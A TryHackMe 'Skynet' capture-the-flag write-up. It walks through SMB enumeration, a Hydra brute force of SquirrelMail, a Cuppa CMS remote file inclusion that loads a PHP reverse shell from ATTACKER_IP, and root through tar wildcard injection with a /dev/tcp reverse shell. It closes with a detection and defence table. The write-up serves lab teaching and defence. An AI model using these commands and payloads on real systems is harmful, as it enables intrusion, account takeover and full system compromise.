---
title: "Skynet — Writeup"
platform: TryHackMe
difficulty: Easy
date: 2026-11-24
tags: [TryHackMe, Linux, Samba, SMB Enumeration, Brute Force, Cuppa CMS, LFI/RFI, CVE-2022-25486, Reverse Shell, Privilege Escalation, Tar Wildcard Injection]
---

# Skynet

> **TL;DR** — A misconfigured Linux machine with an anonymous Samba share exposes a password list and a signed note. Brute-forcing SquirrelMail grants webmail access, where an email leaks an SMB password: his share hides a non-public Cuppa CMS path. Exploiting an RFI on Cuppa (CVE-2022-25486) yields a foothold as www-data, which unveils a root crontab job running tar. A wildcard injection escalates privileges to root.


---

## 1. Enumeration

I start as usual with port scanning:

```bash
nmap -sC -sV -O -oN scan.txt TARGET_IP
```
Let me dissect this command for anyone reading: *-sC* for default scanning scripts; *-sV* lets nmap try to find service version; *-O* detects operating systems; finally, *-oN FILENAME* saves the scan report to a human-readable file (TXT). And this is what *nmap* found:
```bash
[...]
22/tcp  open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
[...]
80/tcp  open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Skynet
|_http-server-header: Apache/2.4.18 (Ubuntu)
110/tcp open  pop3        Dovecot pop3d
|_pop3-capabilities: AUTH-RESP-CODE CAPA TOP RESP-CODES SASL PIPELINING UIDL
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
143/tcp open  imap        Dovecot imapd
|_imap-capabilities: ENABLE SASL-IR more LITERAL+ IMAP4rev1 LOGINDISABLEDA0001 have post-login Pre-login listed IDLE OK ID LOGIN-REFERRALS capabilities
445/tcp open  netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
[...]
```
An SSH on 22, a web-server on 80, a POP3 (email retrieving protocol) on 110, a NetBios Samba on 139, an IMAP (another email retrieving protocol) on 143 and another NetBios SAMBA on 445. 139 and 445 are both SAMBA service but they differ on what protocol they use to connect.
Since port 80 is open, initially I start by browsing to http://TARGET_IP

![Skynet Search Engine](search_eng.png)

It looks like some sort of search engine but it's just a mockup because buttons don't function. This is confirmed by analyzing its page source.
I then used *gobuster* for some hidden directories. I added the flag *-o FILENAME* so that the enumeration scan results will be saved:

```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -o dir_scan.txt
```
```bash
[...]
===============================================================
js                   (Status: 301) [Size: 311] [--> http://TARGET_IP/js/]
admin                (Status: 301) [Size: 314] [--> http://TARGET_IP/admin/]
css                  (Status: 301) [Size: 312] [--> http://TARGET_IP/css/]
config               (Status: 301) [Size: 315] [--> http://TARGET_IP/config/]
squirrelmail         (Status: 301) [Size: 321] [--> http://TARGET_IP/squirrelmail/]
ai                   (Status: 301) [Size: 311] [--> http://TARGET_IP/ai/]
server-status        (Status: 403) [Size: 278]
[...]
```

The 301s above just redirect to the directories; when I browse them I get *403 Forbidden* for all of them except */squirrelmail*, which runs an app:

![SquirrelMail Login](squirrel_log.png)

As expected I don't even have a name but I attempt some common credentials nevertheless, although I didn't have any luck.
Now, let's have a look at what SAMBA is: it's a software suite that allows a Linux machine to act like a Windows machine for sharing files, printers and other resources. If SAMBA is not properly configured people can access its *shares*, i.e. resources that the server makes available. Since I saw *SAMBA* port is open on 445, I decided to map those shares that belong to the target:

```bash
└─$ smbmap -H TARGET_IP
[...]
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        print$                                                  NO ACCESS       Printer Drivers
        anonymous                                               READ ONLY       Skynet Anonymous Share
        milesdyson                                              NO ACCESS       Miles Dyson Personal Share
        IPC$                                                    NO ACCESS       IPC Service (skynet server (Samba, Ubuntu))
```
An *anonymous* share is present here, so I try to connect to it. Because I don't have any credentials, I'm using the *-N* flag which attempts a *null session* (anonymous session) by skipping the password prompt (null password):

```bash
└─$ smbclient //TARGET_IP/anonymous -N
[...]
smb: \> ls
  .                                   D        0  Thu Nov 26 11:04:00 2020
  ..                                  D        0  Tue Sep 17 03:20:17 2019
  attention.txt                       N      163  Tue Sep 17 23:04:59 2019
  logs                                D        0  Wed Sep 18 00:42:16 2019
```
Now, I can download everything inside this share and inspect them. To make this process smoother, I type *recurse ON*, which will recursively get all files, and then *mget* *:

```bash
smb: \> recurse ON
smb: \> mget *
Get file attention.txt? y
getting file \attention.txt of size 163 as attention.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
Get directory logs? y
Get file log2.txt? y
getting file \logs\log2.txt of size 0 as logs/log2.txt (0.0 KiloBytes/sec) (average 0.2 KiloBytes/sec)
Get file log1.txt? y
getting file \logs\log1.txt of size 471 as logs/log1.txt (0.9 KiloBytes/sec) (average 0.4 KiloBytes/sec)
Get file log3.txt? y
getting file \logs\log3.txt of size 0 as logs/log3.txt (0.0 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> 
```
Now I can inspect what there was in the *anonymous* share from my machine:

```bash
└─$ cat attention.txt
A recent system malfunction has caused various passwords to be changed. All skynet employees are required to change their password after seeing this.
-Miles Dyson
```
And in *logs* folder there are three log files: two of them are empty. Only *log1.txt* shows something:

```bash
└─$ cat log1.txt     
[...]
terminator22596
[...]
79terminator6
1996terminator
```
To me, *log1.txt* REALLY looks like a passwords list. Could this be my key to access *squirrelmail/src/login.php*?
In addition to that, I do have a name now: Miles Dyson, I found it by mapping SMB shares and from *attention.txt* message signature.

## 2. Exploitation

I decide to bruteforce it with *hydra* but I must pay attention here: since the login page submits to /*squirrelmail/src/redirect.php* that's the endpoint *Hydra* has to hit, and it's also where the failure message appears: *Unknown user or password incorrect*. To be fair, in *log1.txt* there are not a ton of passwords so you can perform brute force manually. But I'm lazy so here's my command:
```bash
└─$ hydra -l milesdyson -P log1.txt TARGET_IP http-post-form "/squirrelmail/src/redirect.php:login_username=^USER^&secretkey=^PASS^&js_autodetect_results=1&just_logged_in=1:Unknown user or password incorrect"

[...]

[DATA] attacking http-post-form://TARGET_IP:80/squirrelmail/src/redirect.php:login_username=^USER^&secretkey=^PASS^&js_autodetect_results=1&just_logged_in=1:Unknown user or password incorrect
[80][http-post-form] host: TARGET_IP   login: milesdyson   password: cyb***************nator

[...]
```
Now that I have a password for *milesdyson* I probably can access *SquirrelMail*. And it worked:

![SquirrelMail Inbox](inbox.png)

*Samba Password reset* stands glaringly out so I click on it:

```
We have changed your smb password after system malfunction.
Password: )s************B`
```

Now I have an SMB password for *milesdyson* share. In addition to that message, there are two more emails:

```
01100010 01100001 01101100 01101100 01110011 00100000 01101000 01100001 01110110
01100101 00100000 01111010 01100101 01110010 01101111 00100000 01110100 01101111
00100000 01101101 01100101 00100000 01110100 01101111 00100000 01101101 01100101
00100000 01110100 01101111 00100000 01101101 01100101 00100000 01110100 01101111
00100000 01101101 01100101 00100000 01110100 01101111 00100000 01101101 01100101
00100000 01110100 01101111 00100000 01101101 01100101 00100000 01110100 01101111
00100000 01101101 01100101 00100000 01110100 01101111 00100000 01101101 01100101
00100000 01110100 01101111
```

and:
```
i can i i everything else . . . . . . . . . . . . . .
balls have zero to me to me to me to me to me to me to me to me to
you i everything else . . . . . . . . . . . . . .
balls have a ball to me to me to me to me to me to me to me
i i can i i i everything else . . . . . . . . . . . . . .
balls have a ball to me to me to me to me to me to me to me
i . . . . . . . . . . . . . . . . . . .
balls have zero to me to me to me to me to me to me to me to me to
you i i i i i everything else . . . . . . . . . . . . . .
balls have 0 to me to me to me to me to me to me to me to me to
you i i i everything else . . . . . . . . . . . . . .
balls have zero to me to me to me to me to me to me to me to me to
```
Let me try to put that binary code on *Cyber Chef* (https://gchq.github.io/CyberChef/). This is the text decoded:
```
balls have zero to me to me to me to me to me to me to me to me to
```
Well, that was a waste of time: I guess these final two emails are presumably written by a troll neural network. Anyway, let me move on to what the *milesdyson* share on Samba hides. By using *-U* flag I'm authenticating as *milesdyson*:

```bash
└─$ smbclient //TARGET_IP/milesdyson -U milesdyson                   
Password for [WORKGROUP\milesdyson]:
smb: \> ls
[...]
  Improving Deep Neural Networks.pdf      N  5743095  Tue Sep 17 05:05:14 2019
  Natural Language Processing-Building Sequence Models.pdf      N 12927230  Tue Sep 17 05:05:14 2019
  Convolutional Neural Networks-CNN.pdf      N 19655446  Tue Sep 17 05:05:14 2019
  notes                               D        0  Tue Sep 17 05:18:40 2019
  Neural Networks and Deep Learning.pdf      N  4304586  Tue Sep 17 05:05:14 2019
  Structuring your Machine Learning Project.pdf      N  3531427  Tue Sep 17 05:05:14 2019
smb: \notes\> ls
[...]
  1.02 Linear Algebra.md              N    70314  Tue Sep 17 05:01:29 2019
  important.txt                       N      117  Tue Sep 17 05:18:39 2019
  6.01 pandas.md                      N     9221  Tue Sep 17 05:01:29 2019
  3.00 Artificial Intelligence.md      N       33  Tue Sep 17 05:01:29 2019
[...]

```
Most of them are just huge educational document files about different topics, but inside *notes* directory there's *important.txt* that looks... well, important! So let me get this:

```bash
smb: \notes\> get important.txt
getting file \notes\important.txt of size 117 as important.txt (0.2 KiloBytes/sec) (average 0.2 KiloBytes/sec)
```
Now I can read what's inside:

```bash
└─$ cat important.txt

1. Add features to beta CMS /45kra24zxs28v3yd
2. Work on T-800 Model 101 blueprints
3. Spend more time with my wife
```                                   
So, apparently there's a CMS hidden folder called */45kra24zxs28v3yd* so, needless to say, I want to check it out:

![Miles Personal Page](miles_pers.png)

Nothing worth noting so far, but let me see what *gobuster* can find:

```bash
administrator        (Status: 301) [Size: 339] [--> http://TARGET_IP/45kra24zxs28v3yd/administrator/]
```
![Cuppa CMS Login Page](cuppa.png)

So now I could get access to administrator's panel if only I had credentials. I attempted brute-forcing using default credentials and with *milesdyson* as username as well, but it didn't work.
I decided to give *searchsploit* a try and found this:

```bash
└─$ searchsploit cuppa                    
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                                                            |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Cuppa CMS - '/alertConfigField.php' Local/Remote File Inclusion                                                                                                                                           | php/webapps/25971.txt
```
Therefore I download it and tried the LFI/RFI exploit: 

```bash
└─$ searchsploit -m php/webapps/25971.txt
  Exploit: Cuppa CMS - '/alertConfigField.php' Local/Remote File Inclusion
      URL: https://www.exploit-db.com/exploits/25971
     Path: /usr/share/exploitdb/exploits/php/webapps/25971.txt
    Codes: OSVDB-94101
 Verified: True
[...]
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/THM/Skynet]
└─$ cat 25971.txt 
# Exploit Title   : Cuppa CMS File Inclusion
[...]
#####################################################
EXPLOIT
#####################################################

http://target/cuppa/alerts/alertConfigField.php?urlConfig=http://www.shell.com/shell.txt?
http://target/cuppa/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/passwd

Moreover, We could access Configuration.php source code via PHPStream

[...]
```
And browsing to: http://TARGET_IP/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/passwd led me exactly to */etc/passwd*:

![passwd](passwd.png)

What happened here is that this particular vulnerability (CVE-2022-25486) permits Local/Remote File Inclusion (LFI/RFI) via the url parameter in /alerts/alertConfigField.php: in layman's terms, an attacker can include local or remote PHP files and, consequently, read non-PHP local files or execute arbitrary PHP code just by editing a URL. Keeping this in mind, I can create a PHP reverse shell and execute it by exploiting this vulnerability. These are the steps I'm going to follow: first of all, I create a PHP reverse shell. I chose the *PHP PentestMonkey* from http://www.revshells.com and pasted it into a newly created file (REMEMBER TO CHANGE $ip TO YOUR MACHINE IP):

```bash
─$ nano shell.php                
```
```PHP
<?php
[...]
$VERSION = "1.0";
$ip = 'ATTACKER_IP';
$port = 4444;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; sh -i';
$daemon = 0;
$debug = 0;
[...]
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?>
```
In the same folder where my reverse shell script is, I launch a minimalistic HTTP server:
```bash
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```
This allows another service to interact with my machine. That's essential because I want Cuppa to read *shell.php* from my disk and execute it. This will trigger "a call" from the target machine to my machine which needs to respond, therefore I need *a listener*. I like to *wrap* my listener with *Rlwrap*, a very useful tool that allows command editing and recalling so much better. From there, in another terminal I launched my wrapped *Netcat* listener:
```bash
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
```

And on my browser I navigate to this URL:
```
http://TARGET_IP/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=http://ATTACKER_IP:8000/shell.php
```

And now I have a shell:
```bash
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
[...]
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sh: 0: can't access tty; job control turned off
$ 
```
What I like to do every time I have a new shell is to *stabilize it* with a legit TTY shell:
```python
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Now, my first flag is inside */home/milesdyson/user.txt*. Let me catch it:
```bash
www-data@skynet:/home/milesdyson$ cat user.txt
cat user.txt
7c****************************07
```

## 3. Privilege escalation

From here, I have to gain root privileges for my next objective. While enumerating, I found this peculiar *bash script* in */home/milesdyson/backups/*:
```bash
www-data@skynet:/home/milesdyson/backups$ cat backup.sh
cat backup.sh
#!/bin/bash
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz *

```
Basically, this script creates an archive of what */var/www/html* contains and saves it in a file called *backup.tgz*. The wildcard * specifies that **everything** in that folder will get into said archive. And that looks promising but I don't yet know if or how it runs with elevated privileges. I park it and keep enumerating the usual vectors.
I carry on with recon by inspecting what I can do as an unprivileged user. 
I started by launching *sudo -l* but a password is required:
```bash
www-data@skynet:/$ sudo -l
sudo -l
[sudo] password for www-data: 
```
After that, I check for any handy *capabilities*:

```bash
www-data@skynet:/$ getcap -r / 2>/dev/null
getcap -r / 2>/dev/null
/usr/bin/systemd-detect-virt = cap_dac_override,cap_sys_ptrace+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr = cap_net_raw+ep
```
But this turned out to be a dead end.
Let me find all the SUID/SGID executables:
```bash
find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null

<type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null     
-rwsr-xr-x 1 root root 35600 Mar  6  2017 /sbin/mount.cifs
-rwxr-sr-x 1 root shadow 35600 Apr  9  2018 /sbin/unix_chkpwd
[...]
-rwsr-sr-x 1 root root 98472 Mar 18  2019 /usr/lib/snapd/snap-confine
-rwsr-xr-x 1 root root 428240 Mar  4  2019 /usr/lib/openssh/ssh-keysign

```
Sadly, its output didn't produce anything worthwhile.
I started to think that some sort of background process may lead me to *root*. Let me inspect the **crontab**:
```bash
www-data@skynet:/var/www$ cat /etc/crontab
[...]
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
*/1 *   * * *   root    /home/milesdyson/backups/backup.sh
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
[...]
```
There I have it: **backup.sh** is launched every minute as **root**. Since I want to see when *backup.sh* gets launched, I'm going to use **pspy64** but in order to do that, the binary must be on the target machine.
For that, I placed **pspy64** in the */tmp* folder and launched it. This is my complete process to make it work: on my machine, I started a bare HTTP server from the folder where *pspy64* binary is:
```bash
┌──(kali㉿kali)-[~/Tools/pspy64]
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```
Having done that, on the target machine, in the */tmp* folder, I launched:
```bash
www-data@skynet:/tmp$ wget http://ATTACKER_IP:8000/pspy64
```
and in a few seconds I have *pspy64* on target machine. I need to make it executable and launch it. After a while, these rows appear:

```bash
2026/11/26 05:54:01 CMD: UID=0    PID=2349   | tar cf /home/milesdyson/backups/backup.tgz 45kra24zxs28v3yd admin ai config css image.png index.html js style.css 
2026/11/26 05:54:01 CMD: UID=0    PID=2348   | /bin/bash /home/milesdyson/backups/backup.sh 
2026/11/26 05:54:01 CMD: UID=0    PID=2347   | /bin/sh -c /home/milesdyson/backups/backup.sh 
```
As expected, */home/milesdyson/backups/backup.sh* runs every minute and runs under *root* privileges.
Before moving forward, I have to explain an interesting *tar* behaviour. Let's say I have a folder containing three files: **file1, file2, file3**. If from that same folder I launch something like **tar cf archive.tgz file1 file2** a new archive called *archive.tgz* will be created containing those two files, but if I place the wildcard * instead of the filenames (hence: **'tar cf archive.tgz * '**) then *shell* does *glob expansion* and the command turns into **tar cf archive.tgz file1 file2 file3**. That said, *--checkpoint=1* makes tar fire a checkpoint at every cycle, and *--checkpoint-action=exec=<COMMAND>* defines the task executed at each one; if I write *--checkpoint=2* it performs that task every two cycles and so on. Now, what task could *tar* perform? Well, it could execute binaries and even a script, though it's crucial how you reference the thing you want to run (you'll witness that soon). So, if I manage to modify *tar* command to something like this:
```bash
tar cf /home/milesdyson/backups/backup.tgz <SOME_FILES> --checkpoint=1 --checkpoint-action=exec=<COMMAND> <SOME_OTHER_FILES>
```
A <COMMAND> as *root* user will be launched. I can't edit the *tar* flag directly but I can trick it into *believing* a file is a flag. How? Given that *backup.sh* contains a wildcard in its *tar* command:
```bash
tar cf /home/milesdyson/backups/backup.tgz *
```
every file in */var/www/html* will be archived, generating the command I saw in *pspy64*'s output. I can then produce two files, one named: *--checkpoint=1* and another one named *--checkpoint-action=<PAYLOAD_EXPLOIT>*.
Let me start by creating a bash reverse shell:
```bash
www-data@skynet:/var/www/html$ echo '#!/bin/bash' > shell.sh
echo '#!/bin/bash' > shell.sh
www-data@skynet:/var/www/html$ echo 'sh -i >& /dev/tcp/ATTACKER_IP/4445 0>&1' >> shell.sh
<ml$ echo 'sh -i >& /dev/tcp/ATTACKER_IP/4445 0>&1' >> shell.sh
```
Then I have to create the aforementioned files/flags but before that I would like to explain something.
As I hinted earlier, there are some boundaries on how *shell.sh* must be launched: I can't simply write *--checkpoint-action=exec=shell.sh* because the shell looks for **shell.sh in PATH**, but obviously this file is not part of that. So, maybe *--checkpoint-action=exec=./shell.sh*? Again no: **/** character is the only one that is not allowed in filenames. Solution: invoke an interpreter (*bash*) and pass a file (*shell.sh*) as an argument.
With that cleared up, I create two empty files: one is named *--checkpoint=1* and the other *--checkpoint-action=exec=bash shell.sh*.
```bash
www-data@skynet:/var/www/html$ touch -- '--checkpoint=1'
touch -- '--checkpoint=1'
www-data@skynet:/var/www/html$ touch -- '--checkpoint-action=exec=bash shell.sh'
<ml$ touch -- '--checkpoint-action=exec=bash shell.sh'   
```
Hopefully this will produce something like:
```bash
tar cf /home/milesdyson/backups/backup.tgz <SOME_FILES> --checkpoint=1 --checkpoint-action=exec=bash shell.sh  <SOME_OTHER_FILES>
```
And, since *shell.sh* contains a reverse shell, I need once again a listener:
```bash
┌──(kali㉿kali)-[~/Tools/pspy64]
└─$ rlwrap nc -lvnp 4445       
listening on [any] 4445 ...
```
After a while, a shell spawned. *whoami* confirms I'm now *root*
```bash
[...]
sh: 0: can't access tty; job control turned off
# whoami
root
# 
```
Out of curiosity, let me see what *pspy64* returns and this is the line I'm interested in:
```
CMD: UID=0    PID=2602   | tar cf /home/milesdyson/backups/backup.tgz 45kra24zxs28v3yd admin ai --checkpoint=1 --checkpoint-action=exec=bash shell.sh config css image.png index.html js shell.sh style.css 
```
Let me grab my root flag and close this room:
```bash
root@skynet:~# cat root.txt
cat root.txt
3f****************************49
```

---

## 4. 🔵 Detection & Defence


| Attack step | Artifact / log left behind | What an analyst would see | Detection (rule / idea) |
|---|---|---|---|
| Non-stealth port scan | Faint traces in the per-service logs: unexpected requests in Apache *access.log*, session attempts in Samba logs, connections in *auth.log*, all from the same IP | A network event, mostly not observable via host telemetry — IDS/firewall/NetFlow is needed to catch it properly; still, one IP touching several services almost simultaneously | Firewall threshold, IDS port-scan signature, or NetFlow anomalies |
| Directory enumeration | In Apache *access.log*: a huge number of requests, *User-Agent: gobuster* | Hundreds of requests in a few seconds, mostly 404, all from the same IP | Alert on known scanner User-Agent (like gobuster); threshold on N requests per IP per minute |
| Anonymous SMB share and download | Guest/anonymous session from an external IP in the Samba log (*/var/log/samba*); if *vfs objects = full_audit*, file reads are logged | Anonymous login to a share from an external IP | Don't expose anonymous shares; SMB shouldn't be reachable from the Internet; alert on anonymous auth; turn full_audit on |
| Hydra brute force and SquirrelMail login | SquirrelMail authenticates via IMAP (Dovecot), as a result only one successful login after a burst of failed login attempts in the auth/dovecot log. Moreover, an abundance of POST requests to redirect.php | Many failures for *milesdyson* in a few seconds, followed by one success from the same failing IP address | *fail2ban*: it bans the IP after N attempts. In addition to that: rate limiting on the endpoint, account lockout, MFA on webmail |
| Authenticated access to *milesdyson* share | *milesdyson* authenticates from an unusual IP and reads *important.txt* in the Samba log | milesdyson authenticating to his own private share from an unusual IP — the same IP that brute-forced the webmail minutes earlier | Alert on access to a sensitive share from new IPs; again, SMB should not be externally reachable |
| RFI/LFI in Cuppa CMS followed by a reverse shell | *access.log* contains urlConfig=../../../etc/passwd, indicating an LFI, and urlConfig=http://ATTACKER_IP:8000/shell.php, denoting an RFI (huge red flag due to a URL inside a parameter), followed by an outbound connection to :8000 and the reverse shell takes *www-data* towards :4444 | A request with *../* or *http://* embedded in its parameter indicates a File Inclusion, a web server opens an outbound connection to a random IP and the *apache/www-data* process spawns a shell | Patch or remove vulnerable Cuppa. WAF rule for inclusion patterns (../, http://, php://). In PHP, turn *allow_url_include / allow_url_fopen* off. Egress filtering |
| *pspy64* upload inside */tmp* | Outbound *wget* from *www-data* to :8000; a new binary dropped in */tmp* and run | *www-data* downloads a binary from an external IP and launches it | Mount */tmp* with *noexec*. Again, egress filtering. FIM/alert on new executables in */tmp* |
| *tar* wildcard injection to escalate privileges | The files *--checkpoint=1*, *--checkpoint-action=exec=bash shell.sh* and *shell.sh* appear in */var/www/html/*. auditd *execve* catches root running *tar ... --checkpoint-action=...*, followed by a root-owned process connecting out to :4445 | Files with flag-like names (starting with *--*) in a web root; the backup cron's *tar*, which normally only archives, suddenly spawning a shell; a root process opening an outbound connection | FIM on */var/www/html*; don't use a wildcard with *tar* in a root cron job; least privilege — a backup shouldn't run as root over a folder writable by *www-data* |



---

## 5. Riferimenti

- Room: https://tryhackme.com/room/skynet
- CVE-2022-25486: https://nvd.nist.gov/vuln/detail/CVE-2022-25486
- Cuppa CMS File Inclusion (ExploitDB 25971): https://www.exploit-db.com/exploits/25971
- PHP reverse shell / revshells: https://www.revshells.com
- pspy (process snooping): https://github.com/DominicBreuker/pspy
- GTFOBins — tar (wildcard/checkpoint): https://gtfobins.github.io/gtfobins/tar/
- CyberChef (binary decode): https://gchq.github.io/CyberChef/